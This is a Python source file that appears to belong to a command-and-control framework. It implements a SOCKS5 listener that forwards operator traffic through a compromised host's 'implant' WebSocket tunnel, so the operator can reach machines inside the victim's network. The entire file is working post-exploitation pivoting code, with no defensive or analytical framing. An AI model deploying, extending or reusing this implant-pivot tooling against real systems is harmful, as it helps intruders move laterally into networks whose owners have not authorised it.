"""SOCKS5 (CONNECT only) listener that pivots through an implant's WSS tunnel.

Operator traffic lands here (e.g. proxychains -> 127.0.0.1:1080), the server
asks the active implant to open a TCP connection to the target, then relays
bidirectionally over the tunnel.
"""
import asyncio
import json
import logging
import socket
import uuid

from . import crypto


class SocksChannel:
    def __init__(self, cid, mgr):
        self.cid = cid
        self.mgr = mgr
        self.queue = asyncio.Queue()
        self.writer = None
        self.closed = False


class Socks5Server:
    def __init__(self, ws_mgr, db):
        self.mgr = ws_mgr
        self.db = db
        self.log = logging.getLogger("alphax")
        self._server = None
        # NOTE: live channels live in ws_mgr.channels — the WS dispatcher
        # (WsManager.dispatch) looks them up there for connected/data/close.

    async def start(self, host, port, implant_id):
        await self.stop()
        self.implant_id = implant_id
        self._server = await asyncio.start_server(
            lambda r, w: self._handle(r, w, implant_id), host, port)
        self.log.info("SOCKS5 listening on %s:%s via implant %s",
                      host, port, implant_id)
        return self._server

    async def stop(self):
        if self._server is not None:
            self._server.close()
            await self._server.wait_closed()
            self._server = None
            self.log.info("SOCKS5 listener stopped")

    def _socks_reply(self, code):
        return b"\x05" + bytes([code]) + b"\x00\x01" + b"\x00" * 4 + b"\x00\x00"

    async def _handle(self, reader, writer, implant_id):
        cid = None
        try:
            ver, nmethods = await asyncio.wait_for(reader.readexactly(2), 15)
            if ver != 5:
                return
            await reader.readexactly(nmethods)
            writer.write(b"\x05\x00")
            await writer.drain()

            ver, cmd, rsv, atyp = await asyncio.wait_for(reader.readexactly(4), 15)
            if cmd != 1:  # only CONNECT supported
                writer.write(self._socks_reply(0x07))
                await writer.drain()
                return
            if atyp == 1:
                host = socket.inet_ntoa(await reader.readexactly(4))
            elif atyp == 3:
                ln = (await reader.readexactly(1))[0]
                host = (await reader.readexactly(ln)).decode()
            elif atyp == 4:
                host = socket.inet_ntop(socket.AF_INET6, await reader.readexactly(16))
            else:
                writer.write(self._socks_reply(0x08))
                await writer.drain()
                return
            port = int.from_bytes(await reader.readexactly(2), "big")

            cid = uuid.uuid4().hex[:12]
            ch = SocksChannel(cid, self.mgr)
            self.mgr.channels[cid] = ch

            ok = await self.mgr.send(implant_id, {
                "type": "connect", "channel": cid,
                "host": host, "port": port,
            })
            if not ok:
                writer.write(self._socks_reply(0x05))  # connection refused
                await writer.drain()
                return

            try:
                result = await asyncio.wait_for(ch.queue.get(), 20)
            except asyncio.TimeoutError:
                writer.write(self._socks_reply(0x05))
                await writer.drain()
                return
            if not result.get("ok"):
                writer.write(self._socks_reply(0x05))
                await writer.drain()
                return

            writer.write(self._socks_reply(0x00))  # success
            await writer.drain()
            ch.writer = writer

            while True:
                data = await reader.read(65536)
                if not data:
                    break
                sent = await self.mgr.send(implant_id, {
                    "type": "data", "channel": cid,
                    "data": crypto.b64e(data),
                })
                if not sent:
                    break
        except Exception as e:
            self.log.debug("socks channel error: %s", e)
        finally:
            if cid and cid in self.mgr.channels:
                await self.mgr.send(implant_id, {"type": "close", "channel": cid})
                self.mgr.channels.pop(cid, None)
            try:
                writer.close()
            except Exception:
                pass
